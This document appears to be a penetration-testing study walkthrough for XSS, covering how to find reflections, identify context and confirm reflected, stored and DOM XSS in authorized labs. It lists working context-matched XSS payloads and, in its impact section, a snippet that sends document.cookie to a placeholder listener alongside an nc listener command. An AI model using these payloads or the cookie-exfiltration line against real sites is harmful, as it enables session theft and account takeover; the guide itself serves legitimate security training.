# 🪶 XSS & Client-Side — Live Walkthrough

Use only against authorized targets and accounts. Start with the question and the Phase 1 inventory; stop once the required answer is confirmed. For a count, test and verify every relevant entry point, not just the first hit.

## Summary

1. **Prepare:** collect paths, parameters, forms, headers, cookies, scripts and roles; capture a clean request.
2. **Mark:** change one input at a time; find the marker in the immediate response, later views and browser DOM.
3. **Inspect:** identify the exact HTML, attribute, JavaScript or URL context and how special characters are handled.
4. **Confirm:** choose a context-matched payload and observe execution in the browser. Check stored fields and DOM sources independently of immediate reflection.
5. **Close:** record the request, context, execution and exact answer; preserve evidence outside Kali.

| Observation | Meaning | Next |
|---|---|---|
| Marker appears in response | Reflection, not XSS | Inspect context in B; test C |
| Marker appears after a fresh read of saved data | Stored data, not yet XSS | Test the rendering context in D |
| No response reflection | Could be stored, DOM-only, filtered or unused | Check D and E; absence is inconclusive |
| Marker reaches a client-side sink | DOM XSS candidate | Trace and execute in E |
| Payload survives but does not execute | Context, event, browser, CSP or sanitization may differ | Troubleshooting; try a fitting alternative |
| Payload executes in the target origin | XSS confirmed for that path and context | Record evidence; assess delivery and impact |

**Conventions:** `<URL>` is the complete in-scope URL including scheme and port; `<PARAM>` is the input being tested; `<MARKER>` is a unique alphanumeric string such as `zzXSS9f2a`. Replace placeholders including angle brackets. Enter payloads as values in Burp, encoding for their transport **once**; preserve the original method, session and tokens. In the browser, verify the origin of the dialog, not just the HTTP status or reflected text.

## A. Prepare the worklist

In Burp Site map and HTTP history, collect query and body parameters (including JSON), forms, file names, cookies, relevant headers, JS files and writable fields. Send a clean representative request to Repeater and note its normal response. Test one input at a time. If the question points to an unmapped endpoint, return to [Phase 1](<../01-Info-Gathering-and-Recon/🪶 phase-walkthrough-lite.md>) first.

Use a unique marker per input. Keep available sessions/roles separate; refresh expired cookies and CSRF tokens. In-scope browser execution is the proof; do not rely on curl or Repeater alone to execute JavaScript.

## B. Find reflection and context

1. Send `<MARKER>` in one input; search **all occurrences** in the raw response. Note the surrounding HTML or script and whether it is also rendered in a browser.
2. Send the following as the same value; inspect what arrives around every occurrence. Keep the marker unique:

```text
zzXSS9f2a'"<>`\/
```

3. Record whether quotes, angle brackets and backslashes are preserved, escaped, stripped or encoded. Check both raw response and DevTools **Elements**: HTML entities can be decoded in attributes by the browser. Reflection is only a lead.

| Where the marker lands | Check | Go to |
|---|---|---|
| HTML text | Are tags parsed, or is `<` encoded? | C: HTML |
| Quoted/unquoted attribute | Which quote ends it? Is the attribute an event or URL? | C: attribute/URL |
| Inside a script or JS string | Quote/backslash handling, template literal or direct expression; can `</script>` close the element? | C: JavaScript |
| HTML comment | Does `-->` survive? | C: comment |
| No immediate reflection | Check later views and scripts/DOM, not just the response | D and E |

## C. Reflected XSS — match the context

Replace the input with a payload matching the **actual** surrounding markup. Examples are starting points, not universal polyglots:

| Context | Example value | Trigger / condition |
|---|---|---|
| HTML body | `<script>alert(document.domain)</script>` | Rendered as HTML; script allowed |
| HTML body, script tag blocked | `<img src=x onerror=alert(document.domain)>` or `<svg onload=alert(document.domain)>` | Event handler survives and is allowed |
| Double-quoted attribute | `" onmouseover="alert(document.domain)" x="` | Hover the resulting element; adapt quote to context |
| Single-quoted attribute | `' onmouseover='alert(document.domain)' x='` | Hover; inspect resulting element |
| Entire `href` value | `javascript:alert(document.domain)` | Click the link; scheme must be accepted |
| Double-quoted JS string | `";alert(document.domain);//` | Quote is not safely escaped; adapt suffix to script |
| Single-quoted JS string | `';alert(document.domain);//` | Same, for single quotes |
| Inside an HTML `<script>` element | `</script><img src=x onerror=alert(document.domain)>` | Closing tag survives; HTML parser closes the script even inside a JS string |
| HTML comment | `--><img src=x onerror=alert(document.domain)><!--` | Comment closure survives |

Send in Repeater, then **render the response in the target origin**: use Burp's response-in-browser function or reproduce the request through the proxied browser. For POST/JSON, a GET URL is not equivalent. Interact with the element if needed. A popup from the target origin confirms execution; a changed response, raw payload or `200` does not. Record URL, method, parameter, context, payload and how to trigger it.

**If blocked:** compare raw response and rendered DOM to identify what was removed or encoded. Try another compatible tag/event from the table; for an attribute, try the appropriate quote or a valid event on that element. Change case or use HTML entities in an attribute only where the relevant parser decodes them. URL/double encoding helps only if the application actually performs the corresponding decode. Retest execution; survival alone is not a bypass. More variants: [cheatsheet](<./📜 cheatsheet.md>).

## D. Stored XSS

1. Mark a write surface: comment, profile/display name, ticket, review, upload filename, or a logged header. Use a harmless unique value and retain the submit request.
2. Make a **fresh** request to each relevant view: the object page, listing, moderation/admin view and another authorized role if available. A submit confirmation or `200`/`302` alone does not establish persistence.
3. For each rendering, inspect its context as in B. Submit the matching payload from C, reopen the saved item and verify execution in the viewer's browser. Record the submit and render URLs, role and trigger.
4. If only your own account can trigger it, record it as self-XSS or limited impact; do not assume it reaches another user. If another role cannot be tested, state that limitation rather than claiming cross-user impact.

Avoid changing existing users' data or leaving active payloads behind unnecessarily; clean up your test entry when permitted.

## E. DOM XSS — source → sink

DOM behavior may occur without a marker in the HTTP response. In the browser, change the query string or fragment with a unique marker; inspect **Elements** and use DevTools Sources/search/breakpoints to follow it. A fragment (`#...`) is not sent in the HTTP request. A server-reflected value can also later flow into a DOM sink; classification depends on the actual path.

| Sources to trace | Sinks to inspect |
|---|---|
| `location.search`, `location.hash`, `location.href`, `document.URL`, `document.referrer`, `window.name`, message data | `document.write`, `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `eval`, `new Function`, string timers, jQuery HTML/selector methods, URL or `href` assignments |

Search the **actual scripts loaded by the browser**, including inline scripts; pretty-print minified code in DevTools. If saving a script for a quick search, use its exact URL and the required authorized session:

```bash
mkdir -p recon
curl -sk "<JS_URL>" -o "recon/js-<NAME>.js"
grep -nE 'location\.(search|hash|href)|document\.(URL|referrer|write)|innerHTML|outerHTML|insertAdjacentHTML|eval\(|new Function' "recon/js-<NAME>.js"
```

Trace data through decoding, validation and sanitization to the sink; a source and sink in the same file are only a lead. Pick the payload for the actual sink and context:

```text
HTML insertion via innerHTML:  <img src=x onerror=alert(document.domain)>
Clickable href assignment:     javascript:alert(document.domain)
```

Put the encoded value in the actual source (e.g. the relevant query parameter or fragment), load it in the browser, and perform the required interaction. `innerHTML` normally does not execute inserted `<script>` elements, so test an event-bearing element instead. A URL assignment or selector is not automatically executable: browser behavior, sanitization and CSP matter. Confirm the dialog, source, sink and delivery URL; a locally editable `window.name` alone may be self-XSS unless a victim can be induced to receive it.

## F. Impact and close

- **Proof normally suffices:** record target origin, input/source, sink/context, exact payload, request and trigger. Distinguish reflected, stored and DOM execution from mere reflection/persistence. Submit the exact answer.
- **If the question explicitly requires impact:** use only authorized test accounts and permitted callback infrastructure. For a cookie-read question, start `nc -nvlp <PORT>` on a reachable authorized listener, then adapt this JavaScript to the **confirmed** XSS context:

  ```javascript
  new Image().src='http://<LISTENER_IP>:<PORT>/?c='+encodeURIComponent(document.cookie)
  ```

  Deliver it to the authorized test viewer and read the request in the listener. Test listener reachability first; CSP, HTTPS mixed-content rules or network controls can block the callback. `HttpOnly` cookies cannot be read with `document.cookie`, and an empty or missing callback does not disprove XSS. Never send credentials to an external service.

- **If an authorized action is required:** capture the real same-origin request in Burp and adapt its method, parameters and fresh CSRF token to run from the confirmed XSS context. Use a harmless, reversible action and independently verify the result; a request being sent does not prove it succeeded. Do not assume a generic token name or endpoint.
- **Completeness:** revisit each relevant input and stored view, each role available, and likely DOM sources. Count confirmed vulnerable entry points according to the question, not marker occurrences. Save reproducible requests and notes outside Kali before a reset.

## Troubleshooting

| Problem | Action |
|---|---|
| Marker absent | Check request encoding, session and spelling; inspect later views and DOM sources. Absence from one response does not rule out XSS. |
| Marker reflected but no popup | Inspect the actual context/DOM, event trigger and JS console. Confirm the browser made the same request and origin. |
| Characters escaped or stripped | Test one character at a time, match the parser and try a compatible alternative; do not assume double encoding works. |
| Attribute payload does nothing | Check quote type and element; hover/click if required, or choose an event supported by that element. |
| Stored marker only on confirmation page | Reload the saved item/view separately; inspect other authorized roles and rendering contexts. |
| DOM marker found but no execution | Trace to the sink and test its actual context; check sanitization, event, CSP and browser console. |
| Dialog blocked or script refused | Inspect CSP and console; a blocked payload is not confirmed execution. A different valid sink/event may be needed. |
| Kali resets | Restore saved notes/requests from host storage and refresh sessions. |

For extended variants and worked examples, see the [full walkthrough](<./🧭 phase-walkthrough.md>), [cheatsheet](<./📜 cheatsheet.md>) and [XSS labs](<./🧪 LABS/xss.md>).
